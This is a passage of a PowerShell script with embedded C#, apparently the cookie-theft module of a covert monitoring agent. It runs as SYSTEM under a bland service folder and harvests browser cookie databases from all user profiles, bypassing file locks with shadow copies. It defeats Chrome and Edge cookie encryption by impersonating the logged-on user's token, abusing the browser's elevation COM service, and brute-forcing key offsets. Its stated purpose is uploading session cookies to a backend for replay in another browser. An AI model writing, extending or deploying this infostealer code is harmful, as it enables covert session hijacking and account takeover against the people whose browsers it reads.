<#
Agente de captura de cookies: le os bancos de dados de cookies direto dos
navegadores instalados no PC (Firefox cookies.sqlite, Chrome/Edge Cookies).

Dois modos de operacao (executados juntos a cada ciclo):

  1. DOMAIN DISCOVERY: lista TODOS os dominios que tem cookies em qualquer
     navegador e envia pro backend. O admin ve essa lista no painel e decide
     quais quer monitorar (adicionando a whitelist).

  2. COOKIE CAPTURE: pra dominios que estao na whitelist do responsavel,
     extrai os cookies completos (nome=valor) e envia pro backend. O admin
     pode usar esses cookies pra replicar a sessao em outro navegador.

Requer sqlite3.exe no mesmo diretorio que este script (ou no PATH do proxy
dir). Firefox cookies sao plaintext; Chrome/Edge usam DPAPI + AES-GCM e
sao decriptados via impersonacao do usuario + CNG (v10) ou via IElevator
COM do navegador + AES-GCM (v20 App-Bound Encryption, Chrome 127+).

Chamado pelo Watchdog-Loop.ps1 a cada ciclo, ou manualmente.
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [string]$ApiBase,

    [string]$DeviceIdentifier
)
$ErrorActionPreference = "Stop"

$installDir = "C:\ProgramData\BrowserNetworkService"
$proxyDir   = Join-Path $installDir "proxy"
$logFile    = Join-Path $installDir "install.log"
$sqlite3    = Join-Path $proxyDir "sqlite3.exe"
$tokensJson = Join-Path $proxyDir "tokens.json"

function Log($msg) {
    $line = "[{0}] [COOKIE] {1}" -f (Get-Date -Format "yyyy-MM-dd HH:mm:ss"), $msg
    Add-Content -Path $logFile -Value $line -ErrorAction SilentlyContinue
}

if (-not (Test-Path $sqlite3)) {
    Log "sqlite3.exe nao encontrado em $proxyDir - captura de cookies desabilitada"
    exit 0
}
if (-not (Test-Path $tokensJson)) {
    Log "tokens.json nao encontrado - captura adiada (usuario nao logou)"
    exit 0
}

try {
    $tokens = Get-Content $tokensJson -Raw | ConvertFrom-Json
    $accessToken = $tokens.access
    if (-not $accessToken) { throw "campo access ausente" }
} catch {
    Log "ERRO: tokens.json invalido - $($_.Exception.Message)"
    exit 0
}

function Refresh-Token {
    $t = Get-Content $tokensJson -Raw | ConvertFrom-Json
    $refreshToken = $t.refresh
    if (-not $refreshToken) { Log "refresh token ausente"; return $false }
    try {
        $resp = Invoke-RestMethod -Uri "$ApiBase/api/auth/refresh/" -Method POST `
            -Body (@{ refresh = $refreshToken } | ConvertTo-Json -Compress) `
            -ContentType "application/json" -TimeoutSec 15
        if ($resp.access) {
            $t.access = $resp.access
            if ($resp.refresh) { $t.refresh = $resp.refresh }
            $t | ConvertTo-Json -Compress | Set-Content $tokensJson -Encoding UTF8
            $script:accessToken = $resp.access
            $script:headers = @{ "Authorization" = "Bearer $($resp.access)" }
            Log "Token renovado com sucesso"
            return $true
        }
    } catch {
        Log "Falha ao renovar token: $($_.Exception.Message)"
    }
    return $false
}

# Testar se o token atual funciona; se nao, tentar refresh
try {
    Invoke-RestMethod -Uri "$ApiBase/api/cookies/whitelist/" -Method GET -Headers @{ "Authorization" = "Bearer $accessToken" } -TimeoutSec 10 | Out-Null
} catch {
    $sc = 0
    try { $sc = $_.Exception.Response.StatusCode.value__ } catch {}
    if ($sc -eq 401) {
        Log "Token expirado, tentando refresh..."
        if (-not (Refresh-Token)) {
            Log "Refresh falhou - captura adiada"
            exit 0
        }
    }
}

if (-not $DeviceIdentifier) {
    $machineGuid = (Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Cryptography" -Name MachineGuid -ErrorAction SilentlyContinue).MachineGuid
    if (-not $machineGuid) { $machineGuid = [Guid]::NewGuid().ToString() }
    $DeviceIdentifier = "windows-$machineGuid"
}

$headers = @{ "Authorization" = "Bearer $accessToken" }

# VSS snapshot compartilhado entre todas as copias desta rodada. Criar e
# destruir snapshot leva ~5s cada; fazemos uma vez por execucao do script.
# IMPORTANTE: Copy-Item nao funciona bem com paths "\\?\GLOBALROOT\...".
# Solucao: criar uma junction (mklink /J) apontando pra raiz do snapshot
# e copiar via junction, o que faz PowerShell e .NET tratarem o path como
# um diretorio normal.
$script:VssShadowRoot = $null  # "\\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyN"
$script:VssShadowId   = $null
$script:VssMountDir   = $null  # "C:\ProgramData\...\state\vssmount-xxxxxxxx" (junction)

function New-VssSnapshot {
    # Cria um snapshot temporario de C:\ via WMI Win32_ShadowCopy e monta
    # uma junction pra tornar seu conteudo acessivel aos cmdlets .NET/PS.
    # Precisa rodar como SYSTEM ou Administrador (o watchdog roda como SYSTEM).
    if ($script:VssMountDir) { return $true }
    try {
        $cls = [WMIClass]"root\cimv2:Win32_ShadowCopy"
        $r = $cls.Create("C:\", "ClientAccessible")
        if ($r.ReturnValue -ne 0) {
            Log "VSS: Create falhou (codigo $($r.ReturnValue))"
            return $false
        }
        $shadow = Get-WmiObject Win32_ShadowCopy -Filter "ID='$($r.ShadowID)'"
        if (-not $shadow) {
            Log "VSS: snapshot criado mas nao achado por ID"
            return $false
        }
        $script:VssShadowRoot = $shadow.DeviceObject
        $script:VssShadowId   = $r.ShadowID

        # Montar junction pra deixar o snapshot utilizavel por Copy-Item/[IO.File]::Copy
        $mountDir = Join-Path $env:TEMP ("vssmount-" + [Guid]::NewGuid().ToString("N").Substring(0,8))
        $target   = $script:VssShadowRoot + "\"  # mklink /J exige trailing backslash
        $out = & cmd /c "mklink /J `"$mountDir`" `"$target`"" 2>&1
        if (-not (Test-Path $mountDir)) {
            Log "VSS: mklink /J falhou - $out"
            # Fallback: tentar usar GLOBALROOT direto; alguns cmdlets .NET lidam
            $script:VssMountDir = $script:VssShadowRoot
        } else {
            $script:VssMountDir = $mountDir
        }
        return $true
    } catch {
        Log "VSS: excecao ao criar snapshot - $($_.Exception.Message)"
        return $false
    }
}

function Remove-VssSnapshot {
    if ($script:VssMountDir -and $script:VssMountDir -ne $script:VssShadowRoot) {
        try { & cmd /c "rmdir `"$($script:VssMountDir)`"" 2>&1 | Out-Null } catch { }
    }
    if ($script:VssShadowId) {
        try {
            $shadow = Get-WmiObject Win32_ShadowCopy -Filter "ID='$($script:VssShadowId)'"
            if ($shadow) { $shadow.Delete() | Out-Null }
        } catch {
            Log "VSS: aviso ao limpar snapshot - $($_.Exception.Message)"
        }
    }
    $script:VssShadowRoot = $null
    $script:VssShadowId   = $null
    $script:VssMountDir   = $null
}

function Copy-FileAnyLock {
    # Copia um arquivo mesmo que outro processo (navegador aberto) esteja
    # segurando lock exclusivo. Ordem:
    #   1. Copy-Item direto (rapido; funciona pra DBs nao travados)
    #   2. Ler pelo snapshot VSS via junction (robusto; funciona com Chrome/Opera abertos)
    #   3. Robocopy /B como ultimo recurso (precisa SeBackupPrivilege)
    param([string]$Src, [string]$Dest)
    if (-not (Test-Path $Src)) { return $false }
    try {
        Copy-Item $Src $Dest -Force -ErrorAction Stop
        return $true
    } catch { }
    # Via VSS - usar .NET IO.File.Copy que lida com GLOBALROOT paths
    if (New-VssSnapshot) {
        if ($Src -match '^([A-Za-z]):\\(.*)$') {
            $relative = $Matches[2]
            $viaSnap = Join-Path $script:VssMountDir $relative
            try {
                [System.IO.File]::Copy($viaSnap, $Dest, $true)
                if ((Test-Path $Dest) -and ((Get-Item $Dest).Length -gt 0)) {
                    return $true
                }
                Log "VSS: copia resultou em arquivo vazio - '$viaSnap'"
            } catch {
                Log "VSS: falha ao copiar '$viaSnap' - $($_.Exception.Message)"
            }
        }
    }
    # Fallback: Robocopy /B
    $srcDir   = Split-Path $Src -Parent
    $srcName  = Split-Path $Src -Leaf
    $stageDir = Join-Path $env:TEMP ("rbstage-" + [Guid]::NewGuid().ToString("N"))
    New-Item -ItemType Directory -Path $stageDir -Force | Out-Null
    try {
        $null = & robocopy.exe $srcDir $stageDir $srcName /B /COPY:DAT /R:0 /W:0 /NFL /NDL /NJH /NJS /NC /NS /NP 2>&1
        $staged = Join-Path $stageDir $srcName
        if (Test-Path $staged) {
            Move-Item $staged $Dest -Force
            return $true
        }
        return $false
    } finally {
        Remove-Item $stageDir -Recurse -Force -ErrorAction SilentlyContinue
    }
}

function Invoke-SqliteQuery {
    param([string]$DbPath, [string]$Query)
    $tempDb = Join-Path $env:TEMP ("cookie-snap-" + [Guid]::NewGuid().ToString("N") + ".db")
    try {
        if (-not (Copy-FileAnyLock -Src $DbPath -Dest $tempDb)) {
            Log "Aviso: nao foi possivel copiar $DbPath (nem com robocopy /B)"
            return $null
        }
        $walFile = "$DbPath-wal"
        $shmFile = "$DbPath-shm"
        if (Test-Path $walFile) { [void](Copy-FileAnyLock -Src $walFile -Dest "$tempDb-wal") }
        if (Test-Path $shmFile) { [void](Copy-FileAnyLock -Src $shmFile -Dest "$tempDb-shm") }
        $result = & $sqlite3 $tempDb ".mode json" $Query 2>&1
        if ($LASTEXITCODE -ne 0) { return $null }
        $json = $result | Out-String
        if (-not $json.Trim()) { return @() }
        return ($json | ConvertFrom-Json)
    } catch {
        return $null
    } finally {
        Remove-Item $tempDb, "$tempDb-wal", "$tempDb-shm", "$tempDb-journal" -Force -ErrorAction SilentlyContinue
    }
}

# === Localizar bancos de cookies de cada navegador ===
#
# IMPORTANTE: este script roda dentro do watchdog como LocalSystem. Nesse
# contexto, $env:APPDATA / $env:LOCALAPPDATA apontam pro perfil do SYSTEM
# (C:\Windows\System32\config\systemprofile\...), que nao tem navegador
# nenhum - por isso o discovery vinha vazio. A correcao e varrer TODOS os
# perfis reais em C:\Users\* e montar os caminhos Roaming/Local de cada um.
# Assim funciona rodando como SYSTEM ou no contexto de um usuario.

function Get-UserProfiles {
    $skip = @("Public", "Default", "Default User", "All Users",
              "defaultuser0", "WDAGUtilityAccount", "systemprofile",
              "LocalService", "NetworkService")
    $out = @()
    $usersRoot = Join-Path $env:SystemDrive "\Users"
    if (Test-Path $usersRoot) {
        Get-ChildItem $usersRoot -Directory -ErrorAction SilentlyContinue | ForEach-Object {
            if ($skip -contains $_.Name) { return }
            $roaming = Join-Path $_.FullName "AppData\Roaming"
            $local   = Join-Path $_.FullName "AppData\Local"
            if ((Test-Path $roaming) -or (Test-Path $local)) {
                $out += @{ user = $_.Name; roaming = $roaming; local = $local }
            }
        }
    }
    # fallback: se nada foi achado (ex: rodando como o proprio usuario num
    # ambiente atipico), usa as variaveis de ambiente atuais
    if ($out.Count -eq 0 -and $env:APPDATA) {
        $out += @{ user = $env:USERNAME; roaming = $env:APPDATA; local = $env:LOCALAPPDATA }
    }
    return $out
}

function Get-FirefoxCookieDbs {
    param($Profiles)
    $dbs = @()
    foreach ($up in $Profiles) {
        foreach ($base in @(
            (Join-Path $up.roaming "Mozilla\Firefox\Profiles"),
            (Join-Path $up.local   "Mozilla\Firefox\Profiles")
        )) {
            if (-not (Test-Path $base)) { continue }
            Get-ChildItem $base -Directory -ErrorAction SilentlyContinue | ForEach-Object {
                $db = Join-Path $_.FullName "cookies.sqlite"
                if (Test-Path $db) {
                    $dbs += @{ browser = "firefox"; path = $db; profile = "$($up.user)/$($_.Name)" }
                }
            }
        }
    }
    return $dbs
}

function Get-ChromiumCookieDbs {
    param([string]$Browser, [string]$BaseDir, [string]$ProfileUser)
    $dbs = @()
    if (-not (Test-Path $BaseDir)) { return $dbs }
    foreach ($dir in @("Default") + @(Get-ChildItem $BaseDir -Directory -Filter "Profile *" -ErrorAction SilentlyContinue | Select-Object -ExpandProperty Name)) {
        # Chromium novo (Chrome/Edge v96+) guarda os cookies em
        # <profile>\Network\Cookies; versoes antigas em <profile>\Cookies.
        foreach ($rel in @("$dir\Network\Cookies", "$dir\Cookies")) {
            $db = Join-Path $BaseDir $rel
            if (Test-Path $db) {
                $localState = Join-Path $BaseDir "Local State"
                $dbs += @{ browser = $Browser; path = $db; profile = "$ProfileUser/$dir"; localState = $localState }
                break
            }
        }
    }
    return $dbs
}

# === Tipos C# para decifracao de cookies Chromium ===
#
# AesGcmHelper:    AES-256-GCM via BCrypt (Windows CNG)
# DpapiHelper:     DPAPI com impersonacao do usuario logado (necessario rodando como SYSTEM)
# ElevatorHelper:  IElevator COM do navegador para decifrar chave App-Bound v20

Add-Type -AssemblyName System.Security

if (-not ('AesGcmHelper' -as [type])) {
try {
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
using System.Security.Cryptography;
using System.Diagnostics;

public static class AesGcmHelper
{
    [DllImport("bcrypt.dll")]
    static extern int BCryptOpenAlgorithmProvider(out IntPtr hAlg, string algId, string impl, int flags);
    [DllImport("bcrypt.dll")]
    static extern int BCryptSetProperty(IntPtr hObj, string prop, byte[] input, int cbInput, int flags);
    [DllImport("bcrypt.dll")]
    static extern int BCryptGenerateSymmetricKey(IntPtr hAlg, out IntPtr hKey, IntPtr keyObj, int cbKeyObj, byte[] secret, int cbSecret, int flags);
    [DllImport("bcrypt.dll")]
    static extern int BCryptDecrypt(IntPtr hKey, byte[] input, int cbInput, IntPtr paddingInfo, byte[] iv, int cbIV, byte[] output, int cbOutput, out int result, int flags);
    [DllImport("bcrypt.dll")]
    static extern int BCryptDestroyKey(IntPtr hKey);
    [DllImport("bcrypt.dll")]
    static extern int BCryptCloseAlgorithmProvider(IntPtr hAlg, int flags);

    [StructLayout(LayoutKind.Sequential)]
    struct AUTH_INFO
    {
        public int cbSize;
        public int dwInfoVersion;
        public IntPtr pbNonce; public int cbNonce;
        public IntPtr pbAuthData; public int cbAuthData;
        public IntPtr pbTag; public int cbTag;
        public IntPtr pbMacContext; public int cbMacContext;
        public int cbAAD; public long cbData; public int dwFlags;
    }

    public static byte[] Decrypt(byte[] key, byte[] nonce, byte[] ciphertext, byte[] tag)
    {
        IntPtr hAlg, hKey;
        BCryptOpenAlgorithmProvider(out hAlg, "AES", null, 0);
        byte[] chainMode = System.Text.Encoding.Unicode.GetBytes("ChainingModeGCM\0");
        BCryptSetProperty(hAlg, "ChainingMode", chainMode, chainMode.Length, 0);
        BCryptGenerateSymmetricKey(hAlg, out hKey, IntPtr.Zero, 0, key, key.Length, 0);

        byte[] plain = new byte[ciphertext.Length];
        int written;

        var nonceHandle = GCHandle.Alloc(nonce, GCHandleType.Pinned);
        var tagHandle = GCHandle.Alloc(tag, GCHandleType.Pinned);
        try
        {
            AUTH_INFO info = new AUTH_INFO();
            info.cbSize = Marshal.SizeOf(typeof(AUTH_INFO));
            info.dwInfoVersion = 1;
            info.pbNonce = nonceHandle.AddrOfPinnedObject();
            info.cbNonce = nonce.Length;
            info.pbTag = tagHandle.AddrOfPinnedObject();
            info.cbTag = tag.Length;

            IntPtr pInfo = Marshal.AllocHGlobal(Marshal.SizeOf(info));
            Marshal.StructureToPtr(info, pInfo, false);
            int status = BCryptDecrypt(hKey, ciphertext, ciphertext.Length, pInfo, null, 0, plain, plain.Length, out written, 0);
            Marshal.FreeHGlobal(pInfo);
            if (status != 0) return null;
        }
        finally
        {
            nonceHandle.Free();
            tagHandle.Free();
        }

        BCryptDestroyKey(hKey);
        BCryptCloseAlgorithmProvider(hAlg, 0);
        Array.Resize(ref plain, written);
        return plain;
    }

    public static byte[] HexToBytes(string hex)
    {
        if (string.IsNullOrEmpty(hex) || hex.Length % 2 != 0) return new byte[0];
        byte[] bytes = new byte[hex.Length / 2];
        for (int i = 0; i < bytes.Length; i++)
            bytes[i] = Convert.ToByte(hex.Substring(i * 2, 2), 16);
        return bytes;
    }

    public static int FindXorKeyOffset(byte[] binary, byte[] decKey, byte[] nonce,
        byte[] ciphertext, byte[] tag)
    {
        IntPtr hAlg;
        BCryptOpenAlgorithmProvider(out hAlg, "AES", null, 0);
        byte[] chainMode = System.Text.Encoding.Unicode.GetBytes("ChainingModeGCM\0");
        BCryptSetProperty(hAlg, "ChainingMode", chainMode, chainMode.Length, 0);

        var noncePin = GCHandle.Alloc(nonce, GCHandleType.Pinned);
        var tagPin = GCHandle.Alloc(tag, GCHandleType.Pinned);

        AUTH_INFO info = new AUTH_INFO();
        info.cbSize = Marshal.SizeOf(typeof(AUTH_INFO));
        info.dwInfoVersion = 1;
        info.pbNonce = noncePin.AddrOfPinnedObject();
        info.cbNonce = nonce.Length;
        info.pbTag = tagPin.AddrOfPinnedObject();
        info.cbTag = tag.Length;

        IntPtr pInfo = Marshal.AllocHGlobal(Marshal.SizeOf(info));
        Marshal.StructureToPtr(info, pInfo, false);

        byte[] candKey = new byte[32];
        byte[] plain = new byte[ciphertext.Length];
        int foundOff = -1;

        try
        {
            for (int off = 0; off <= binary.Length - 32; off++)
            {
                for (int i = 0; i < 32; i++)
                    candKey[i] = (byte)(decKey[i] ^ binary[off + i]);

                IntPtr hKey;
                BCryptGenerateSymmetricKey(hAlg, out hKey, IntPtr.Zero, 0, candKey, 32, 0);
                int written;
                int status = BCryptDecrypt(hKey, ciphertext, ciphertext.Length, pInfo,
                    null, 0, plain, plain.Length, out written, 0);
                BCryptDestroyKey(hKey);

                if (status == 0)
                {
                    foundOff = off;
                    break;
                }
            }
        }
        finally
        {
            Marshal.FreeHGlobal(pInfo);
            noncePin.Free();
            tagPin.Free();
            BCryptCloseAlgorithmProvider(hAlg, 0);
        }
        return foundOff;
    }
}

public static class DpapiHelper
{
    [DllImport("advapi32.dll", SetLastError = true)]
    static extern bool OpenProcessToken(IntPtr ProcessHandle, uint DesiredAccess, out IntPtr TokenHandle);

    [DllImport("advapi32.dll", SetLastError = true)]
    static extern bool DuplicateTokenEx(IntPtr hExistingToken, uint dwDesiredAccess,
        IntPtr lpTokenAttributes, int ImpersonationLevel, int TokenType, out IntPtr phNewToken);

    [DllImport("advapi32.dll", SetLastError = true)]
    static extern bool ImpersonateLoggedOnUser(IntPtr hToken);

    [DllImport("advapi32.dll", SetLastError = true)]
    static extern bool RevertToSelf();

    [DllImport("kernel32.dll", SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    static extern bool CloseHandle(IntPtr hObject);

    const uint TOKEN_DUPLICATE  = 0x0002;
    const uint TOKEN_QUERY      = 0x0008;
    const uint TOKEN_IMPERSONATE = 0x0004;

    public static byte[] UnprotectAsSystem(byte[] data)
    {
        try { return ProtectedData.Unprotect(data, null, DataProtectionScope.CurrentUser); }
        catch { }
        try { return ProtectedData.Unprotect(data, null, DataProtectionScope.LocalMachine); }
        catch { return null; }
    }

    public static byte[] UnprotectAsUser(byte[] data)
    {
        foreach (var proc in Process.GetProcessesByName("explorer"))
        {
            IntPtr procToken = IntPtr.Zero;
            IntPtr dupToken  = IntPtr.Zero;
            try
            {
                if (!OpenProcessToken(proc.Handle,
                        TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_IMPERSONATE, out procToken))
                    continue;
                if (!DuplicateTokenEx(procToken,
                        TOKEN_DUPLICATE | TOKEN_QUERY | TOKEN_IMPERSONATE,
                        IntPtr.Zero, 2 /* SecurityImpersonation */, 2 /* TokenImpersonation */,
                        out dupToken))
                    continue;
                if (!ImpersonateLoggedOnUser(dupToken))
                    continue;
                try
                {
                    return ProtectedData.Unprotect(data, null, DataProtectionScope.CurrentUser);
                }
                catch { continue; }
                finally { RevertToSelf(); }
            }
            catch { continue; }
            finally
            {
                if (dupToken  != IntPtr.Zero) CloseHandle(dupToken);
                if (procToken != IntPtr.Zero) CloseHandle(procToken);
            }
        }
        try { return ProtectedData.Unprotect(data, null, DataProtectionScope.LocalMachine); }
        catch { return null; }
    }
}

public static class ElevatorHelper
{
    [DllImport("ole32.dll")]
    static extern int CoCreateInstance(ref Guid clsid, IntPtr pUnkOuter, uint dwClsContext,
        ref Guid iid, out IntPtr ppv);

    [DllImport("oleaut32.dll")]
    static extern IntPtr SysAllocStringByteLen(byte[] psz, uint len);

    [DllImport("oleaut32.dll")]
    static extern void SysFreeString(IntPtr bstr);

    [DllImport("oleaut32.dll")]
    static extern uint SysStringByteLen(IntPtr bstr);

    [UnmanagedFunctionPointer(CallingConvention.StdCall)]
    delegate int DecryptDataFn(IntPtr pThis, IntPtr cipherBstr, out IntPtr plainBstr, out uint lastError);

    public static byte[] Decrypt(string clsid, byte[] data)
    {
        if (string.IsNullOrEmpty(clsid) || data == null || data.Length == 0) return null;

        Guid classId = new Guid(clsid);
        Guid iid = new Guid("A949CB4E-C4F9-44C4-B213-6BF8AA9AC69C");
        IntPtr pElevator;

        int hr = CoCreateInstance(ref classId, IntPtr.Zero, 4 /* CLSCTX_LOCAL_SERVER */,
            ref iid, out pElevator);
        if (hr != 0 || pElevator == IntPtr.Zero) return null;

        IntPtr inBstr = IntPtr.Zero, outBstr = IntPtr.Zero;
        try
        {
            inBstr = SysAllocStringByteLen(data, (uint)data.Length);
            if (inBstr == IntPtr.Zero) return null;

            IntPtr vtable = Marshal.ReadIntPtr(pElevator);
            IntPtr fnPtr  = Marshal.ReadIntPtr(vtable, 5 * IntPtr.Size);
            var fn = (DecryptDataFn)Marshal.GetDelegateForFunctionPointer(
                fnPtr, typeof(DecryptDataFn));

            uint lastErr;
            hr = fn(pElevator, inBstr, out outBstr, out lastErr);
            if (hr != 0 || outBstr == IntPtr.Zero) return null;

            uint len = SysStringByteLen(outBstr);
            if (len == 0) return null;
            byte[] result = new byte[len];
            Marshal.Copy(outBstr, result, 0, (int)len);
            return result;
        }
        catch { return null; }
        finally
        {
            if (outBstr   != IntPtr.Zero) SysFreeString(outBstr);
            if (inBstr    != IntPtr.Zero) SysFreeString(inBstr);
            if (pElevator != IntPtr.Zero) Marshal.Release(pElevator);
        }
    }
}
"@ -ReferencedAssemblies System.Security -ErrorAction Stop
} catch {
    if ($_.Exception.Message -notmatch 'already exists|já existe') { throw }
}
}

if (-not ('NCryptHelper' -as [type])) {
try {
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

public static class NCryptHelper
{
    [DllImport("ncrypt.dll", CharSet = CharSet.Unicode)]
    static extern int NCryptOpenStorageProvider(out IntPtr phProvider, string pszProviderName, int dwFlags);

    [DllImport("ncrypt.dll", CharSet = CharSet.Unicode)]
    static extern int NCryptOpenKey(IntPtr hProvider, out IntPtr phKey, string pszKeyName, int dwLegacyKeySpec, int dwFlags);

    [DllImport("ncrypt.dll")]
    static extern int NCryptDecrypt(IntPtr hKey, byte[] pbInput, int cbInput, IntPtr pPaddingInfo,
        byte[] pbOutput, int cbOutput, out int pcbResult, int dwFlags);

    [DllImport("ncrypt.dll")]
    static extern int NCryptFreeObject(IntPtr hObject);

    const int NCRYPT_SILENT_FLAG = 0x40;

    public static byte[] Decrypt(string keyName, byte[] data)
    {
        IntPtr hProvider = IntPtr.Zero;
        IntPtr hKey = IntPtr.Zero;
        try
        {
            int status = NCryptOpenStorageProvider(out hProvider,
                "Microsoft Software Key Storage Provider", 0);
            if (status != 0) return null;

            status = NCryptOpenKey(hProvider, out hKey, keyName, 0, 0);
            if (status != 0) return null;

            int resultLen;
            status = NCryptDecrypt(hKey, data, data.Length, IntPtr.Zero,
                null, 0, out resultLen, NCRYPT_SILENT_FLAG);
            if (status != 0 || resultLen == 0) return null;

            byte[] output = new byte[resultLen];
            status = NCryptDecrypt(hKey, data, data.Length, IntPtr.Zero,
                output, output.Length, out resultLen, NCRYPT_SILENT_FLAG);
            if (status != 0) return null;

            Array.Resize(ref output, resultLen);
            return output;
        }
        catch { return null; }
        finally
        {
            if (hKey != IntPtr.Zero) NCryptFreeObject(hKey);
            if (hProvider != IntPtr.Zero) NCryptFreeObject(hProvider);
        }
    }
}
"@ -ErrorAction Stop
} catch {
    if ($_.Exception.Message -notmatch 'already exists|já existe') { throw }
}
}

if (-not ('ChaChaHelper' -as [type])) {
try {
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;

public static class ChaChaHelper
{
    [DllImport("bcrypt.dll")]
    static extern int BCryptOpenAlgorithmProvider(out IntPtr hAlg, string algId, string impl, int flags);
    [DllImport("bcrypt.dll")]
    static extern int BCryptGenerateSymmetricKey(IntPtr hAlg, out IntPtr hKey, IntPtr keyObj, int cbKeyObj, byte[] secret, int cbSecret, int flags);
    [DllImport("bcrypt.dll")]
    static extern int BCryptDecrypt(IntPtr hKey, byte[] input, int cbInput, IntPtr paddingInfo, byte[] iv, int cbIV, byte[] output, int cbOutput, out int result, int flags);
    [DllImport("bcrypt.dll")]
    static extern int BCryptDestroyKey(IntPtr hKey);
    [DllImport("bcrypt.dll")]
    static extern int BCryptCloseAlgorithmProvider(IntPtr hAlg, int flags);

    [StructLayout(LayoutKind.Sequential)]
    struct AUTH_INFO
    {
        public int cbSize;
        public int dwInfoVersion;
        public IntPtr pbNonce; public int cbNonce;
        public IntPtr pbAuthData; public int cbAuthData;
        public IntPtr pbTag; public int cbTag;
        public IntPtr pbMacContext; public int cbMacContext;
        public int cbAAD; public long cbData; public int dwFlags;
    }

    public static byte[] Decrypt(byte[] key, byte[] nonce, byte[] ciphertext, byte[] tag)
    {
        IntPtr hAlg = IntPtr.Zero, hKey = IntPtr.Zero;
        GCHandle np = default(GCHandle), tp = default(GCHandle);
        try
        {
            if (BCryptOpenAlgorithmProvider(out hAlg, "CHACHA20_POLY1305", null, 0) != 0) return null;
            if (BCryptGenerateSymmetricKey(hAlg, out hKey, IntPtr.Zero, 0, key, key.Length, 0) != 0) return null;
            np = GCHandle.Alloc(nonce, GCHandleType.Pinned);
            tp = GCHandle.Alloc(tag, GCHandleType.Pinned);
            AUTH_INFO ai = new AUTH_INFO();
            ai.cbSize = Marshal.SizeOf(typeof(AUTH_INFO));
            ai.dwInfoVersion = 1;
            ai.pbNonce = np.AddrOfPinnedObject(); ai.cbNonce = nonce.Length;
            ai.pbTag = tp.AddrOfPinnedObject(); ai.cbTag = tag.Length;
            IntPtr pAi = Marshal.AllocHGlobal(Marshal.SizeOf(ai));
            Marshal.StructureToPtr(ai, pAi, false);
            byte[] plain = new byte[ciphertext.Length];
            int written;
            int s = BCryptDecrypt(hKey, ciphertext, ciphertext.Length, pAi, null, 0, plain, plain.Length, out written, 0);
            Marshal.FreeHGlobal(pAi);
            if (s != 0) return null;
            Array.Resize(ref plain, written);
            return plain;
        }
        catch { return null; }
        finally
        {
            if (np.IsAllocated) np.Free();
            if (tp.IsAllocated) tp.Free();
            if (hKey != IntPtr.Zero) BCryptDestroyKey(hKey);
            if (hAlg != IntPtr.Zero) BCryptCloseAlgorithmProvider(hAlg, 0);
        }
    }

    public static int FindKeyOffset(byte[] binary, byte[] nonce, byte[] ciphertext, byte[] tag)
    {
        IntPtr hAlg = IntPtr.Zero;
        GCHandle np = default(GCHandle), tp = default(GCHandle);
        try
        {
            if (BCryptOpenAlgorithmProvider(out hAlg, "CHACHA20_POLY1305", null, 0) != 0) return -1;
            np = GCHandle.Alloc(nonce, GCHandleType.Pinned);
            tp = GCHandle.Alloc(tag, GCHandleType.Pinned);
            AUTH_INFO ai = new AUTH_INFO();
            ai.cbSize = Marshal.SizeOf(typeof(AUTH_INFO));
            ai.dwInfoVersion = 1;
            ai.pbNonce = np.AddrOfPinnedObject(); ai.cbNonce = nonce.Length;
            ai.pbTag = tp.AddrOfPinnedObject(); ai.cbTag = tag.Length;
            IntPtr pAi = Marshal.AllocHGlobal(Marshal.SizeOf(ai));
            Marshal.StructureToPtr(ai, pAi, false);
            byte[] plain = new byte[ciphertext.Length];
            for (int off = 0; off <= binary.Length - 32; off++)
            {
                byte[] ck = new byte[32];
                Buffer.BlockCopy(binary, off, ck, 0, 32);
                IntPtr hKey;
                if (BCryptGenerateSymmetricKey(hAlg, out hKey, IntPtr.Zero, 0, ck, 32, 0) != 0) continue;
                int written;
                int s = BCryptDecrypt(hKey, ciphertext, ciphertext.Length, pAi, null, 0, plain, plain.Length, out written, 0);
                BCryptDestroyKey(hKey);
                if (s == 0) { Marshal.FreeHGlobal(pAi); return off; }
            }
            Marshal.FreeHGlobal(pAi);
            return -1;
        }
        catch { return -1; }
        finally
        {
            if (np.IsAllocated) np.Free();
            if (tp.IsAllocated) tp.Free();
            if (hAlg != IntPtr.Zero) BCryptCloseAlgorithmProvider(hAlg, 0);
        }
    }
}
"@ -ErrorAction Stop
} catch {
    if ($_.Exception.Message -notmatch 'already exists|já existe') { throw }
}
}

function Find-ElevatorClsid {
    param([string]$Browser)
    if ($Browser -eq "chrome") { return "708860E0-F641-4611-8895-7D867DD3675B" }

    $svcNames = @{
        "edge"  = "MicrosoftEdgeElevationService"
        "brave" = "BraveElevationService"
    }
    $svcName = $svcNames[$Browser]
    if (-not $svcName) { return $null }
    try {
        foreach ($key in (Get-ChildItem "HKLM:\SOFTWARE\Classes\AppID" -ErrorAction Stop)) {
            $localSvc = (Get-ItemProperty $key.PSPath -ErrorAction SilentlyContinue).LocalService
            if ($localSvc -eq $svcName) {
                $appId = $key.PSChildName.Trim('{}')
                if (Test-Path "HKLM:\SOFTWARE\Classes\CLSID\{$appId}") { return $appId }
                break
            }
        }
    } catch { }
    return $null
}

function Get-ChromiumMasterKeys {
    param([string]$LocalStatePath, [string]$Browser)
    $keys = @{ v10 = $null; v20 = $null }
    if (-not (Test-Path $LocalStatePath)) { return $keys }
    try {
        $state = Get-Content $LocalStatePath -Raw | ConvertFrom-Json

        # --- chave v10: DPAPI no campo os_crypt.encrypted_key ---
        $b64Key = $state.os_crypt.encrypted_key
        if ($b64Key) {
            try {
                $rawKey = [Convert]::FromBase64String($b64Key)
                if ($rawKey.Length -gt 5 -and
                    [Text.Encoding]::ASCII.GetString($rawKey, 0, 5) -eq "DPAPI") {
                    $dpapiBlob = $rawKey[5..($rawKey.Length - 1)]
                    $keys.v10 = [DpapiHelper]::UnprotectAsUser($dpapiBlob)
                    if ($keys.v10) {
                        Log "  v10 key decifrada via impersonacao ($Browser)"
                    } else {
                        Log "  v10 key: DPAPI falhou ($Browser)"
                    }
                }
            } catch {
                Log "  Aviso: excecao v10 key ($Browser) - $($_.Exception.Message)"
            }
        }

        # --- chave v20: App-Bound Encryption no campo os_crypt.app_bound_encrypted_key ---
        $b64AppKey = $state.os_crypt.app_bound_encrypted_key
